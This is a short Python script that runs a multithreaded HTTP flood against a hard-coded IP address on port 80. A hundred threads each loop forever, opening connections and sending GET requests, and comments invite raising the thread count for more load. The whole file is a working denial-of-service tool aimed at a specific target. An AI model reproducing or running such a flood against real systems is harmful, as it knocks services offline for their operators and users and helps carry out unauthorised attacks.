import socket
import threading

# Target host & port
target_ip = "20.30.67.154"
target_port = 80   # Change if your host listens on another port

# Number of threads (increase for more load)
threads = 100

def attack():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((target_ip, target_port))
            s.sendall(b"GET / HTTP/1.1\r\nHost: test\r\n\r\n")
            s.close()
            print("[+] Packet sent")
        except Exception as e:
            print(f"[!] Error: {e}")

# Launch multiple attacker threads
for i in range(threads):
    t = threading.Thread(target=attack)
    t.start()
